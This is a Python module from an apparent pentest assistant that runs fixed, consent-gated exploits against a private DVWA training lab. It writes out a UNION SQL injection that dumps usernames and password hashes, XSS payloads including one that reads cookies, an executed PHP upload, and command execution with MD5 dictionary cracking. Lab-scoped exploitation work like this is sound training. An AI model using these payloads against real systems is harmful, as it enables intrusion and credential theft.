"""Interactive, fixed-action exploitation demonstrations for a locally hosted DVWA LOW lab.

Every action is restricted to a discovered form on an exact allowlisted private IP
under /DVWA/. Payloads are fixed by this module; no user/LLM authored shell or SQL.
Credential examples are DVWA *dummy* accounts/hashes. XSS capture is an on-page
simulation of *dummy inputs* and never calls a collector or external URL.
"""
from __future__ import annotations
from pathlib import Path
from urllib.parse import urlsplit, urlencode
from core.dvwa_exploit_catalog import build_exploit_catalog, CATALOG
from core.dvwa_demo_exploits import DvwaDemoEngine, COMMANDS, _MESSAGE_PATTERN
from core.dvwa_password_recovery import recover_md5
from core.metasploit_dvwa_exploit import MsfDvwaExploitEngine
from datetime import datetime, timezone
from bs4 import BeautifulSoup
import ipaddress
import json
import re
import secrets
import requests

CHOICES = {
    "1": ("DVWA_SQLI_ACCOUNT_HASH_DISCLOSURE", "SQL injection → DVWA sample usernames + password hashes"),
    "2": ("DVWA_XSS_REFLECTED", "Reflected XSS → visible browser alert"),
    "3": ("DVWA_XSS_STORED", "Stored XSS → persistent browser alert"),
    "4": ("DVWA_XSS_COOKIE_READ", "XSS → show DVWA browser-accessible cookies without transmission"),
    "5": ("DVWA_PHP_UPLOAD_PROOF", "PHP file upload → server-side proof and local cleanup"),
}
FORMS = {
    "DVWA_SQLI_DUMMY_CREDENTIALS": ("sqli", "GET", "id"),
    "DVWA_SQLI_ACCOUNT_HASH_DISCLOSURE": ("sqli", "GET", "id"),
    "DVWA_XSS_REFLECTED": ("xss_r", "GET", "name"),
    "DVWA_XSS_STORED": ("xss_s", "POST", "mtxMessage"),
    "DVWA_XSS_DUMMY_CAPTURE": ("xss_r", "GET", "name"),
    "DVWA_XSS_COOKIE_READ": ("xss_r", "GET", "name"),
    "DVWA_PHP_UPLOAD_PROOF": ("upload", "POST", "Upload"),
}
_HASH = re.compile(r"First name:\s*([A-Za-z0-9_.-]{1,40})\s*Surname:\s*([a-fA-F0-9]{32})", re.I)


def _text(response, maximum=65536):
    buf = bytearray()
    for chunk in response.iter_content(4096):
        if len(buf) + len(chunk) > maximum:
            break
        buf.extend(chunk)
    return buf.decode("utf-8", "replace")


def _script_reflects(html, marker):
    doc = BeautifulSoup(html, "html.parser")
    return any(marker in el.get_text() for el in doc.find_all("script"))


def _parse_dummy_accounts(html):
    doc = BeautifulSoup(html, "html.parser")
    found = []
    for block in doc.find_all("pre"):
        for match in _HASH.finditer(block.get_text("\n", strip=True)):
            user, digest = match.group(1), match.group(2).lower()
            if not any(item["username"] == user for item in found):
                found.append({"username": user, "password_md5": digest})
    return found[:5]


def _capture_script(marker):
    # No fetch(), XMLHttpRequest, cookies, document.location or data transmission.
    # The user only enters throwaway demo values into this injected form.
    return ("<script>(function(){var d=document.createElement('div');"
            "d.id='" + marker + "';d.style='background:#fee;padding:16px;border:2px solid red';"
            "d.innerHTML='<b>PenAssist lab-only credential capture simulation</b>' +"
            "'<p>Use fake credentials only. No data is sent anywhere.</p>' +"
            "'<form><input name=\"u\" placeholder=\"demo_user\">' +"
            "'<input name=\"p\" type=\"password\" placeholder=\"demo_password\">' +"
            "'<button>Show captured dummy values</button></form><pre></pre>';"
            "document.body.prepend(d);d.querySelector('form').onsubmit=function(e){"
            "e.preventDefault();d.querySelector('pre').textContent='Captured locally: '+"
            "this.elements.u.value+' / '+this.elements.p.value;};})();</script>")


def _cookie_read_script(marker):
    # Browser-only credential-impact proof: visible on page, never transmitted.
    return ("<script>(function(){var v=document.cookie||'[No readable cookies]';"
            "alert('PENASSIST COOKIE VISIBILITY " + marker + ": '+v);})();</script>")


class LabSuite:
    def __init__(self, policy: dict | None = None, *, session_factory=None):
        self.policy = policy or {}
        self.session_factory = session_factory or requests.Session

    def candidate(self, target, surface, kind):
        if not self.policy.get("enabled") or target is None or surface is None or kind not in FORMS:
            return False
        p = urlsplit(target.url)
        if p.path.rstrip("/") != "/DVWA" or p.scheme != "http":
            return False
        try:
            ip = ipaddress.ip_address(target.host)
            if not ip.is_private and not ip.is_loopback:
                return False
        except ValueError:
            return False
        if target.host not in {str(v) for v in self.policy.get("allowed_hosts", [])}:
            return False
        segment, method, field = FORMS[kind]
        url = target.url.rstrip("/") + "/vulnerabilities/" + segment + "/"
        return any(f.url == url and f.method.upper() == method and field in f.parameters
                   for f in surface.forms)

    @staticmethod
    def _save(session_path, record):
        directory = Path(session_path) / "demo_exploitation"
        directory.mkdir(parents=True, exist_ok=True)
        directory.chmod(0o700)
        outfile = directory / ("dvwa_lab_" + secrets.token_hex(6) + ".json")
        with outfile.open("x", encoding="utf-8") as fp:
            json.dump(record, fp, indent=2)
        outfile.chmod(0o600)
        record["evidence_file"] = str(outfile)
        return record

    def run(self, target, surface, session_path, kind, *, authorized=False, options=None):
        if not self.candidate(target, surface, kind):
            raise ValueError("Blocked: requires exact discovered DVWA LOW form and explicit lab host allowlist.")
        options = options or {}
        # All user-supplied data is validated before network requests.
        row_limit = int(options.get("record_limit", 3))
        if not 1 <= row_limit <= 5:
            raise ValueError("DVWA database row limit must be between 1 and 5.")
        marker_message = str(options.get("message", "PENASSIST XSS"))
        if not re.fullmatch(r"[A-Za-z0-9 _.-]{1,40}", marker_message, re.ASCII):
            raise ValueError("XSS display message must have 1–40 safe ASCII characters.")
        part, method, field = FORMS[kind]
        url = target.url.rstrip("/") + "/vulnerabilities/" + part + "/"
        case = next((x for x in CATALOG if x.kind == kind), None)
        rec = {"id": "DEMO-" + secrets.token_hex(4), "kind": kind, "url": url,
               "expected_output": case.expected if case else "See the selected browser test",
               "plain_english_action": case.meaning if case else "Local DVWA training case",
               "impact_category": case.impact if case else "LAB_TEST",
               "timestamp": datetime.now(timezone.utc).isoformat(),
               "status": "DENIED", "finding": "NOT_TESTED", "approval": "explicit_demo_phrase" if authorized else "not_granted",
               "risk": "HIGH_LAB_ONLY", "method": method, "parameter": field,
               "display_command": case.title if case else "Legacy scoped DVWA lab test",
               "input_preview": "fixed DVWA LOW test payload", "command_output": "",
               "verification_method": "Fixed-purpose, scoped lab verification; exact proof detailed in evidence_note.",
               "evidence_note": "Not executed", "browser_url": ""}
        if not authorized:
            return self._save(session_path, rec)
        client = self.session_factory()
        client.trust_env = False
        timeout = min(max(int(self.policy.get("timeout_seconds", 8)), 2), 15)
        cookies = {"security": "low"}
        token = secrets.token_hex(5).upper()
        try:
            # Mandatory preflight: ensure same exact endpoint returns expected DVWA form.
            with client.get(url, cookies=cookies, timeout=timeout, stream=True, allow_redirects=False) as r:
                doc = BeautifulSoup(_text(r), "html.parser")
                valid_form = r.status_code == 200 and any(
                    f.get("method", "GET").upper() == method and
                    f.select_one('[name="' + field + '"]') is not None
                    for f in doc.find_all("form"))
                rec["preflight_http_code"] = r.status_code
            if not valid_form:
                rec.update(status="INCONCLUSIVE", finding="DVWA_FORM_NOT_CONFIRMED",
                           evidence_note="Expected LOW-security form absent; no exploit submitted.")
                return self._save(session_path, rec)

            if kind in {"DVWA_SQLI_DUMMY_CREDENTIALS", "DVWA_SQLI_ACCOUNT_HASH_DISCLOSURE"}:
                # MySQL-specific bounded UNION: 2 columns as DVWA's LOW SQLi handler expects.
                payload = f"-1' UNION SELECT user,password FROM users LIMIT {row_limit}#"
                rec["input_preview"] = payload
                with client.get(url, params={"id": payload, "Submit": "Submit"},
                                cookies=cookies, timeout=timeout, stream=True, allow_redirects=False) as r:
                    accounts = _parse_dummy_accounts(_text(r)) if r.status_code == 200 else []
                    rec["probe_http_code"] = r.status_code
                rec["database_rows"] = accounts
                rec["dummy_accounts"] = accounts if kind == "DVWA_SQLI_DUMMY_CREDENTIALS" else []
                if accounts:
                    rec.update(status="COMPLETED", finding=("DVWA_DATABASE_ROWS_EXTRACTED" if kind == "DVWA_SQLI_ACCOUNT_HASH_DISCLOSURE"
                                                              else "DVWA_DUMMY_HASHES_EXTRACTED"),
                               command_output="\n".join(f"{x['username']}  MD5:{x['password_md5']}" for x in accounts),
                               verification_method="Distinct user and 32-character hash pairs parsed from DVWA SQLi result blocks.",
                               evidence_note="The submitted UNION query read actual rows from this DVWA instance’s intentionally seeded users table; the values are stored hashes, not plaintext passwords.")
                else:
                    rec.update(status="INCONCLUSIVE", finding="DUMMY_HASHES_NOT_OBSERVED",
                               evidence_note="No username/hash pairs matched the expected DVWA LOW response.")

            elif kind in {"DVWA_XSS_REFLECTED", "DVWA_XSS_DUMMY_CAPTURE", "DVWA_XSS_COOKIE_READ"}:
                marker = "PA23_" + token
                payload = ("<script>alert('" + marker_message + " [" + marker + "]')</script>"
                           if kind == "DVWA_XSS_REFLECTED" else
                           (_cookie_read_script(marker) if kind == "DVWA_XSS_COOKIE_READ" else _capture_script(marker)))
                query = urlencode({"name": payload})
                rec["browser_url"] = url + "?" + query
                rec["input_preview"] = "Active JavaScript in the name GET parameter; no outbound connections."
                rec["browser_proof_state"] = "PENDING_USER_OBSERVATION"
                with client.get(url, params={"name": payload}, cookies=cookies, timeout=timeout,
                                stream=True, allow_redirects=False) as r:
                    reflected = r.status_code == 200 and _script_reflects(_text(r), marker)
                    rec["probe_http_code"] = r.status_code
                if reflected:
                    rec.update(status="COMPLETED", finding="XSS_SCRIPT_IN_RESPONSE_BROWSER_CHECK_REQUIRED",
                               command_output="Script element returned in DVWA HTML. Open browser_url to see " +
                               ("an alert popup." if kind == "DVWA_XSS_REFLECTED" else
                                ("an alert displaying browser-accessible cookies." if kind == "DVWA_XSS_COOKIE_READ" else "a local demo form.")),
                               verification_method="HTML parser finds script element containing the fresh marker. Browser execution must be observed separately.",
                               evidence_note="Script content returned unescaped. The response alone does not prove JavaScript execution.")
                else:
                    rec.update(status="INCONCLUSIVE", finding="XSS_SCRIPT_NOT_REFLECTED",
                               evidence_note="Script not observed as active element in returned HTML.")

            elif kind == "DVWA_XSS_STORED":
                marker = "PA23_" + token
                payload = "<script>alert('" + marker + "')</script>"
                rec["input_preview"] = payload
                with client.post(url, data={"txtName": "PenAssist", "mtxMessage": payload, "btnSign": "Sign Guestbook"},
                                 cookies=cookies, timeout=timeout, stream=True, allow_redirects=False) as r:
                    rec["post_http_code"] = r.status_code
                    _text(r)
                with client.get(url, cookies=cookies, timeout=timeout, stream=True, allow_redirects=False) as r:
                    script_stored = r.status_code == 200 and _script_reflects(_text(r), marker)
                    rec["probe_http_code"] = r.status_code
                rec["browser_url"] = url
                if script_stored:
                    rec.update(status="COMPLETED", finding="STORED_XSS_SCRIPT_PRESENT_BROWSER_CHECK_REQUIRED",
                               command_output="Stored script returned on a NEW GET request. Open the guestbook page to see the alert.",
                               verification_method="A fresh GET after POST contains the unique stored script in the returned HTML.",
                               evidence_note="This proof modifies the DVWA guestbook. Reset the guestbook/database after the demo.")
                else:
                    rec.update(status="INCONCLUSIVE", finding="STORED_XSS_NOT_CONFIRMED",
                               evidence_note="The payload was not detected in a fresh guestbook response.")

            elif kind == "DVWA_PHP_UPLOAD_PROOF":
                filename = "pa23_" + token.lower() + ".php"
                marker = "PENASSIST_PHP_" + token
                content = ('<?php echo "' + marker + '"; '
                           'echo " | PHP_VERSION=" . PHP_VERSION . " | PHP_OS=" . PHP_OS; ?>')
                rec["input_preview"] = "Upload fixed echo-only PHP file: " + filename
                with client.post(url, data={"Upload": "Upload", "MAX_FILE_SIZE": "100000"},
                                 files={"uploaded": (filename, content, "application/x-php")},
                                 cookies=cookies, timeout=timeout, stream=True, allow_redirects=False) as r:
                    rec["post_http_code"] = r.status_code
                    _text(r)
                proof_url = target.url.rstrip("/") + "/hackable/uploads/" + filename
                rec["browser_url"] = proof_url
                with client.get(proof_url, cookies=cookies, timeout=timeout, stream=True, allow_redirects=False) as r:
                    body = _text(r, 4096).strip()
                    verified = (r.status_code == 200 and body.startswith(marker)
                                and "<?php" not in body and len(body) < 512)
                    rec["probe_http_code"] = r.status_code
                rec["cleanup_path"] = "/var/www/html/DVWA/hackable/uploads/" + filename
                # Cleanup only a file on *this* host that has exactly our fixed content.
                local_file = Path(rec["cleanup_path"])
                rec["cleanup_status"] = "MANUAL_REMOVAL_REQUIRED_IF_UPLOADED"
                try:
                    if local_file.is_file() and local_file.read_text(errors="replace") == content:
                        local_file.unlink()
                        rec["cleanup_status"] = "LOCAL_FILE_REMOVED"
                except OSError:
                    rec["cleanup_status"] = "MANUAL_REMOVAL_REQUIRED"
                if verified:
                    rec.update(status="COMPLETED", finding="PHP_UPLOAD_EXECUTION_DEMONSTRATED",
                               command_output=body,
                               verification_method="HTTP GET returned the exact fresh marker generated by a fixed PHP echo file.",
                               evidence_note="A PHP file was uploaded and server-side PHP generated this response. No shell commands or reverse connections were attempted.")
                else:
                    rec.update(status="INCONCLUSIVE", finding="PHP_UPLOAD_EXECUTION_NOT_CONFIRMED",
                               evidence_note="HTTP response did not match expected fixed PHP output.")
        except (requests.RequestException, OSError, ValueError) as exc:
            rec.update(status="ERROR", finding="NOT_VERIFIED", error_type=type(exc).__name__)
        finally:
            client.close()
        return self._save(session_path, rec)


def interactive_dvwa_lab_suite(target, surface, session_path, policy=None,
                               *, verified_web_results=None, input_func=input, print_func=print,
                               engine=None, command_engine=None, msf_engine=None):
    """One integrated recon-driven, human-approved exploitation menu.

    The LLM does not author exploits, SQL statements or shell commands. The menu
    is computed from actual discovered forms; earlier verification can promote
    input confidence, but may not invent new eligible targets.
    """
    suite = engine or LabSuite(policy)
    command = command_engine or DvwaDemoEngine(policy)
    msf = msf_engine or MsfDvwaExploitEngine(policy)
    catalog = build_exploit_catalog(target, surface, policy or {},
                                    web_results=verified_web_results)
    eligible = {item["number"]: item for item in catalog if item["eligible"]}
    if not eligible:
        print_func("[exploit] No DVWA exploits are eligible: no matching discovered forms in the approved scope.")
        return []
    print_func("\n" + "=" * 66)
    print_func("   PENASSIST — RECONNAISSANCE-BASED EXPLOIT CATALOG")
    print_func("=" * 66)
    print_func(f"[scope] {target.url} | {len(eligible)} eligible out of {len(catalog)} supported tests")
    print_func("[meaning] These are real requests against your running DVWA LOW application, not simulated scanner results.")
    print_func("[status] FORM_DISCOVERED = possible test; INPUT_PREVIOUSLY_VERIFIED = a related detection test succeeded.")
    print_func("[safety] A discovered form does not guarantee exploitability. Every request requires your approval.")
    for item in catalog:
        mark = "AVAILABLE" if item["eligible"] else "UNAVAILABLE"
        print_func("  [" + item["number"] + "] " + item["title"] + " [" + mark + "]")
        if not item["eligible"]:
            print_func("      reason: " + item["reason"])
        else:
            print_func("      recon: " + item["recon_evidence"])
            print_func("      evidence status: " + item["evidence_state"])
    records = []
    remaining = dict(eligible)
    while remaining:
        print_func("\nAvailable exploits: " + ", ".join(sorted(remaining)))
        choice = input_func("Select exploit number (0 = finish): ").strip()
        if choice == "0":
            break
        if choice not in remaining:
            print_func("[exploit] Not eligible, already executed, or invalid selection.")
            continue
        item = remaining.pop(choice)
        kind = item["kind"]
        print_func("\n" + "-" * 66)
        print_func("[selected] " + item["title"])
        print_func("[what it does] " + item["meaning"])
        print_func("[expected output] " + item["expected_output"])
        print_func("[recon evidence] " + item["recon_evidence"])
        print_func("[verified previously] " + (item["prior_verification"] or "No; this is a discovery-derived candidate"))
        print_func("[risk] " + item["risk"] + " | [potential impact] " + item["impact"])
        print_func("[scope] Only the identified DVWA form will receive a bounded request.")
        options = {}
        selected_command = None
        if choice == "1":
            count = input_func("How many DVWA database rows should the SQL injection retrieve? [1-5, default 3]: ").strip() or "3"
            if count not in {"1", "2", "3", "4", "5"}:
                print_func("[exploit] Invalid row count; no request sent.")
                continue
            options["record_limit"] = int(count)
            print_func(f"[preview] UNION-based SQLi reads up to {count} username/hash rows from DVWA's users table.")
        elif choice == "2":
            message = input_func("Choose an alert message (letters/numbers/spaces/._-; Enter = PENASSIST XSS): ").strip() or "PENASSIST XSS"
            if not re.fullmatch(r"[A-Za-z0-9 _.-]{1,40}", message, re.ASCII):
                print_func("[exploit] Invalid marker message; no request sent.")
                continue
            options["message"] = message
            print_func("[preview] Injected script invokes a visible JavaScript alert in the browser.")
        elif choice in ("6", "7"):
            print_func("\nChoose the actual server command:")
            for name, (_value, explanation) in COMMANDS.items():
                print_func("  " + name + " — " + explanation)
            selected_command = input_func("Command [whoami/id/hostname/echo; default whoami]: ").strip().lower() or "whoami"
            if selected_command not in COMMANDS:
                print_func("[exploit] Unsupported command; no request sent.")
                continue
            if selected_command == "echo":
                message = input_func("Text to print on DVWA (1-64 safe ASCII characters): ")
                if not _MESSAGE_PATTERN.fullmatch(message):
                    print_func("[exploit] Unsafe or invalid message; no request sent.")
                    continue
                options["message"] = message
            print_func("[preview] DVWA's ping parameter will execute the approved fixed action: " + selected_command)
        consent = input_func("Type EXACTLY EXPLOIT DVWA to authorize ONE exploit request: ") == "EXPLOIT DVWA"
        if kind == "DVWA_METASPLOIT_COMMAND_EXEC":
            result = msf.run(target, surface, session_path, authorized=consent,
                             command=selected_command, message=options.get("message", ""))
        elif kind == "DVWA_COMMAND_EXEC_DEMO":
            result = command.run(target, surface, session_path, authorized=consent,
                                 command=selected_command, message=options.get("message", ""))
        else:
            result = suite.run(target, surface, session_path, kind,
                               authorized=consent, options=options)
        # Hash recovery is an OFFLINE follow-up to an ACTUAL database disclosure.
        # Matching a password requires computing the same MD5, not reversing MD5.
        if kind == "DVWA_SQLI_ACCOUNT_HASH_DISCLOSURE" and result.get("database_rows") and consent:
            params = (policy or {}).get("offline_recovery", {})
            if params is not False and (not isinstance(params, dict) or params.get("enabled", True)):
                params = params if isinstance(params, dict) else {}
                try:
                    recovery = recover_md5(result["database_rows"],
                                          wordlist=params.get("wordlist"),
                                          max_guesses=params.get("max_guesses", 100000),
                                          max_seconds=params.get("max_seconds", 12))
                    result["password_recovery"] = recovery
                    print_func("\n[OFFLINE PASSWORD RECOVERY] This compares dictionary guesses to observed MD5 hashes; it does not decrypt MD5.")
                    for entry in recovery["results"]:
                        print_func("  " + entry["username"] + " => " +
                                   (entry["plaintext"] if entry["recovered"] else "NOT RECOVERED"))
                    print_func("[recovery] " + str(recovery["recovered_count"]) + "/" +
                               str(len(recovery["results"])) + " matched; " +
                               str(recovery["tested_candidates"]) + " candidate(s) tested locally.")
                except (OSError, ValueError) as e:
                    result["password_recovery_error"] = type(e).__name__
                    print_func("[recovery] Dictionary unavailable or invalid; hashes remain available. No online attempts.")
        result["catalog_title"] = item["title"]
        result["recon_evidence"] = item["recon_evidence"]
        result["prior_verification"] = item["prior_verification"]
        result["expected_output"] = item["expected_output"]
        result["plain_english_action"] = item["meaning"]
        result["impact_category"] = item["impact"]
        # Enrich persisted record too: don't silently claim data saved before this point.
        evidence_file = result.get("evidence_file")
        if evidence_file:
            with Path(evidence_file).open("w", encoding="utf-8") as f:
                json.dump({k:v for k,v in result.items() if k != "evidence_file"}, f, indent=2)
        records.append(result)
        print_func("\n" + "=" * 55)
        print_func("[RESULT] " + result["status"] + " / " + result["finding"])
        print_func("[EXPECTED] " + item["expected_output"])
        print_func("[SUBMITTED INPUT] " + result.get("input_preview", "See evidence record"))
        if result.get("password_recovery"):
            print_func("[PASSWORD RECOVERY] See recovered plaintext above. Hashes are one-way; only dictionary matches were recovered.")
        if result.get("command_output"):
            print_func("[ACTUAL SERVER OUTPUT]\n" + result["command_output"])
        else:
            print_func("[ACTUAL] " + result.get("evidence_note", "No immediate server-side proof collected."))
        if result.get("browser_url"):
            print_func("[BROWSER PROOF URL] " + result["browser_url"])
            if consent and kind in {"DVWA_XSS_REFLECTED", "DVWA_XSS_STORED", "DVWA_XSS_COOKIE_READ"} and result.get("status") == "COMPLETED":
                print_func("[browser] Open the link in Kali Firefox to SEE whether JavaScript executes.")
                confirmation = input_func("Did you personally see the expected popup in Firefox? [yes/NO]: ").strip().lower() == "yes"
                result["browser_confirmation"] = ("USER_ATTESTED_EXECUTION" if confirmation else "NOT_CONFIRMED")
                print_func("[browser evidence] " + result["browser_confirmation"] + " (user observation; no automated browser measurement)")
                if evidence_file:
                    with Path(evidence_file).open("w", encoding="utf-8") as f:
                        json.dump({k:v for k,v in result.items() if k != "evidence_file"}, f, indent=2)
        if result.get("cleanup_status"):
            print_func("[cleanup] " + result["cleanup_status"] + " — " + result.get("cleanup_path", ""))
        if kind == "DVWA_XSS_STORED" and result["status"] == "COMPLETED":
            print_func("[cleanup] Stored guestbook script persists until the DVWA guestbook is reset.")
        print_func("[evidence] " + str(result.get("evidence_file", "")))
        print_func("=" * 55)
    return records
